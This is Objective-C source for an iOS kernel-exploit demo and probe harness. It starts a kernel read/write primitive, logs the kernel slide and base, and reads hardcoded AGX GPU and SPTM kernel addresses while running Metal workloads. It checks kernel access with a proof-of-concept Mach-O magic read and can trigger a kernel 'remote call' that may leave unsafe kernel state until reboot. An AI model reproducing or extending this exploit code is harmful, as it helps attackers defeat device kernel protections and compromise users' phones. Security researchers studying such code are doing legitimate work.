#import "bridging_header.h"
#import "demo_target.h"
#import "krw.h"
#import "krw_private.h"
#import "remotecall/duo_milestone.h"

#import <mach-o/loader.h>
#import <Metal/Metal.h>
#import <os/log.h>
#import <sys/sysctl.h>
#import <errno.h>
#import <string.h>
#import <unistd.h>

static void DemoLog(NSString* line) {
    NSLog(@"[Demo] %@", line);
}

#pragma mark - Probe

static NSString* const kProbeFlagAddress = @"agx-uat-flag";
static const uint64_t kProbeAGXFlag = 0xfffffff00adb98c0ULL;
static const uint64_t kProbeAGXRegisterContextID = 0xfffffff0081f097cULL;
static const uint64_t kProbeSPTMHPointer = 0xfffffff0270921b8ULL;
static const uint64_t kProbeSPTMRemoveCtxID = 0xfffffff0270ac974ULL;

static NSString* ProbeHexBytes(const uint8_t* bytes, size_t count) {
    NSMutableString* text = [NSMutableString string];
    for (size_t i = 0; i < count; ++i) [text appendFormat:@"%02x", bytes[i]];
    return text;
}

static NSString* ProbeCounterText(const char* name) {
    uint64_t value = 0;
    size_t size = sizeof(value);
    int rc = sysctlbyname(name, &value, &size, NULL, 0);
    if (rc != 0) return [NSString stringWithFormat:@"%s=ERR(%d,size=%zu)", name, errno, size];
    return [NSString stringWithFormat:@"%s=%llu/%#llx", name, (unsigned long long)value, (unsigned long long)value];
}

static NSString* ProbeCountersSummary(void) {
    static const char* names[] = {
        "kern.sptm.event_counters.RETYPES",
        "kern.sptm.event_counters.SWWA_TLBI_ASID",
        "kern.sptm.event_counters.SWWA_TLBI_ALL",
        "kern.sptm.event_counters.UAT_UNMAP_PROCESSED",
        "kern.sptm.event_counters.UAT_UNMAP_MARKED",
        "kern.sptm.event_counters.UAT_UNMAP_UNMARKED",
    };
    NSMutableArray<NSString*>* parts = [NSMutableArray array];
    for (size_t i = 0; i < sizeof(names) / sizeof(names[0]); ++i) {
        NSString* text = ProbeCounterText(names[i]);
        [parts addObject:[text stringByReplacingOccurrencesOfString:@"kern.sptm.event_counters." withString:@""]];
    }
    return [parts componentsJoinedByString:@" "];
}

static NSString* ProbeRead(NSString* label, uint64_t unslid, uint64_t slide, size_t length) {
    uint64_t address = unslid + slide;
    uint8_t bytes[32] = {0};
    if (length > sizeof(bytes)) length = sizeof(bytes);
    int status = krw_kreadbuf(address, bytes, length);
    if (status != KRWStatusOK) {
        return [NSString stringWithFormat:@"READ %@ @%#llx FAILED status=%d err=%@", label, address, status, krw_last_error()];
    }
    NSString* text = [NSString stringWithFormat:@"READ %@ @%#llx = %@", label, address, ProbeHexBytes(bytes, length)];
    if (length >= 8) {
        uint64_t word = 0;
        memcpy(&word, bytes, sizeof(word));
        text = [text stringByAppendingFormat:@" (u64 %#llx)", word];
    }
    return text;
}

static void ProbeMetalWorkload(NSString* tag, id<MTLDevice> device, void (^add)(NSString*)) {
    @autoreleasepool {
        id<MTLCommandQueue> queue = [device newCommandQueue];
        add([NSString stringWithFormat:@"%@ queue=%p", tag, (__bridge void*)queue]);
        id<MTLBuffer> source = [device newBufferWithLength:(1u << 20) options:MTLResourceStorageModeShared];
        id<MTLBuffer> dest = [device newBufferWithLength:(1u << 20) options:MTLResourceStorageModeShared];
        if (source.contents) memset(source.contents, 0x5a, 1u << 20);
        id<MTLCommandBuffer> commandBuffer = [queue commandBuffer];
        id<MTLBlitCommandEncoder> blit = [commandBuffer blitCommandEncoder];
        [blit copyFromBuffer:source sourceOffset:0 toBuffer:dest destinationOffset:0 size:(1u << 20)];
        [blit endEncoding];
        [commandBuffer commit];
        [commandBuffer waitUntilCompleted];
        uint8_t first = dest.contents ? ((const uint8_t*)dest.contents)[0] : 0;
        add([NSString stringWithFormat:@"%@ blit status=%ld first=%02x", tag, (long)commandBuffer.status, first]);
    }
}

static NSString* ProbeReportPath(void) {
    NSURL* documents = [NSFileManager.defaultManager URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask].firstObject;
    return documents ? [documents URLByAppendingPathComponent:@"probe-report.txt"].path : nil;
}

static void ProbeReportReset(void) {
    NSString* path = ProbeReportPath();
    if (path) [@"" writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:nil];
}

static void ProbeReportAppend(NSString* line) {
    NSString* path = ProbeReportPath();
    if (!path) return;
    NSFileHandle* handle = [NSFileHandle fileHandleForWritingAtPath:path];
    if (!handle) return;
    @try {
        [handle seekToEndOfFile];
        [handle writeData:[[line stringByAppendingString:@"\n"] dataUsingEncoding:NSUTF8StringEncoding]];
        [handle synchronizeFile];
    } @catch (NSException* exception) {
        (void)exception;
    }
    [handle closeFile];
}

void ProbeRun(NSString* mode, void (^completion)(BOOL, NSString*)) {
    void (^finish)(BOOL, NSString*) = [completion copy];
    NSString* probeMode = [mode copy] ?: @"full";
    BOOL doAGX = ![probeMode isEqualToString:@"sptm"];
    BOOL doSPTM = [probeMode isEqualToString:@"full"] || [probeMode isEqualToString:@"sptm"];
    BOOL doMetal = [probeMode isEqualToString:@"full"] || [probeMode isEqualToString:@"metal"];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      ProbeReportReset();
      NSMutableArray<NSString*>* lines = [NSMutableArray array];
      void (^add)(NSString*) = ^(NSString* line) {
        os_log_with_type(OS_LOG_DEFAULT, OS_LOG_TYPE_DEFAULT, "[Probe] %{public}@", line);
        ProbeReportAppend(line);
        @synchronized (lines) {
          [lines addObject:line];
        }
      };
      add([NSString stringWithFormat:@"=== Terminus Probe start (mode=%@) ===", probeMode]);
      char machine[64] = {0};
      size_t machineSize = sizeof(machine);
      sysctlbyname("hw.machine", machine, &machineSize, NULL, 0);
      char build[64] = {0};
      size_t buildSize = sizeof(build);
      sysctlbyname("kern.osversion", build, &buildSize, NULL, 0);
      add([NSString stringWithFormat:@"device=%s build=%s", machine, build]);
      add([@"counters@start " stringByAppendingString:ProbeCountersSummary()]);

      int status = krw_init(^(NSString* line) {
        add([NSString stringWithFormat:@"krw: %@", line]);
      });
      if (status != KRWStatusOK) {
        add([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
        krw_deinit();
        add([@"counters@end " stringByAppendingString:ProbeCountersSummary()]);
        NSString* report = [lines componentsJoinedByString:@"\n"];
        finish(NO, report);
        return;
      }
      KRWInfo info = krw_info();
      add([NSString stringWithFormat:@"slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (doAGX) {
        add(ProbeRead(@"agx-uat-flag(0xdb98c0)", kProbeAGXFlag, info.kernelSlide, 8));
        add(ProbeRead(@"agx-registerContextID", kProbeAGXRegisterContextID, info.kernelSlide, 16));
        add([@"counters@after-agx-reads " stringByAppendingString:ProbeCountersSummary()]);
      }
      if (doSPTM) {
        add(ProbeRead(@"sptm-H-ptr(no-slide)", kProbeSPTMHPointer, 0, 8));
        add(ProbeRead(@"sptm-remove_ctx_id(no-slide)", kProbeSPTMRemoveCtxID, 0, 16));
        add([@"counters@after-sptm-reads " stringByAppendingString:ProbeCountersSummary()]);
      }

      if (doMetal) @autoreleasepool {
        id<MTLDevice> device = MTLCreateSystemDefaultDevice();
        if (!device) {
            add(@"metal: no default device");
        } else {
            add([NSString stringWithFormat:@"metal device=%@", device.name]);
            for (int round = 1; round <= 3; ++round) {
                NSString* tag = [NSString stringWithFormat:@"r%d", round];
                ProbeMetalWorkload(tag, device, add);
                add([NSString stringWithFormat:@"%@ after-workload %@", tag, ProbeCountersSummary()]);
                add(ProbeRead([NSString stringWithFormat:@"%@ %@", tag, kProbeFlagAddress], kProbeAGXFlag, info.kernelSlide, 8));
                usleep(200000);
                add([NSString stringWithFormat:@"%@ after-release %@", tag, ProbeCountersSummary()]);
            }
            add(@"sleep 3s (gpu idle)");
            sleep(3);
            add([@"counters@idle " stringByAppendingString:ProbeCountersSummary()]);
            add(ProbeRead(@"idle agx-uat-flag", kProbeAGXFlag, info.kernelSlide, 8));
            ProbeMetalWorkload(@"wake", device, add);
            add([@"counters@wake " stringByAppendingString:ProbeCountersSummary()]);
            sleep(1);
            add([@"counters@after-wake-idle " stringByAppendingString:ProbeCountersSummary()]);
            add(ProbeRead(@"after-wake agx-uat-flag", kProbeAGXFlag, info.kernelSlide, 8));
        }
      }

      add([@"counters@pre-deinit " stringByAppendingString:ProbeCountersSummary()]);
      int deinitStatus = krw_deinit();
      if (deinitStatus != KRWStatusOK) add([NSString stringWithFormat:@"krw_deinit failed: %@", krw_last_error()]);
      add([@"counters@end " stringByAppendingString:ProbeCountersSummary()]);
      add(@"=== Terminus Probe done ===");

      NSString* report = [lines componentsJoinedByString:@"\n"];
      NSString* path = ProbeReportPath();
      if (path) {
        NSError* writeError = nil;
        if (![report writeToFile:path atomically:YES encoding:NSUTF8StringEncoding error:&writeError]) {
          os_log_with_type(OS_LOG_DEFAULT, OS_LOG_TYPE_DEFAULT, "[Probe] report write failed: %{public}@", writeError);
        }
      }
      finish(deinitStatus == KRWStatusOK, report);
    });
}

void DemoRun(BOOL remoteCall, void (^completion)(BOOL)) {
    void (^finish)(BOOL) = [completion copy];
    dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
      // The app chooses only the mode. KRW derives and validates every live address.
      int status = krw_init(^(NSString* line) {
        DemoLog(line);
      });
      if (status != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"krw_init failed: %@", krw_last_error()]);
          krw_deinit();
          finish(NO);
          return;
      }
      KRWInfo info = krw_info();
      DemoLog([NSString stringWithFormat:@"krw ready slide=%#llx base=%#llx", info.kernelSlide, info.kernelBase]);
      if (!remoteCall) {
          uint32_t magic = 0;
          BOOL passed = krw_kreadbuf(info.kernelBase, &magic, sizeof(magic)) == KRWStatusOK && magic == MH_MAGIC_64;
          DemoLog(passed ? @"KRW POC PASS" : [NSString stringWithFormat:@"KRW POC read failed: magic=%#x error=%@", magic, krw_last_error()]);
          if (krw_deinit() != KRWStatusOK) passed = NO;
          finish(passed);
          return;
      }
      NSString* error = nil;
      if (!RCDemoResolveTarget(&error)) {
          DemoLog([NSString stringWithFormat:@"RemoteCall layout resolution failed: %@", error ?: @"unknown error"]);
          krw_deinit();
          finish(NO);
          return;
      }
      NSError* remoteError = nil;
      BOOL passed = krw_duo_remote_call(^(NSString* line) { DemoLog(line); }, &remoteError);
      if (!passed) DemoLog([NSString stringWithFormat:@"RemoteCall failed: %@", remoteError.localizedDescription ?: @"unknown error"]);
      // An unsafe backend still owns live kernel state. Keep it intact until reboot.
      if (krw_duo_worker_io_quarantined()) {
          DemoLog(@"RemoteCall retained unsafe kernel state; reboot required");
          passed = NO;
      } else if (krw_deinit() != KRWStatusOK) {
          DemoLog([NSString stringWithFormat:@"KRW cleanup failed: %@", krw_last_error()]);
          passed = NO;
      }
      finish(passed);
    });
}
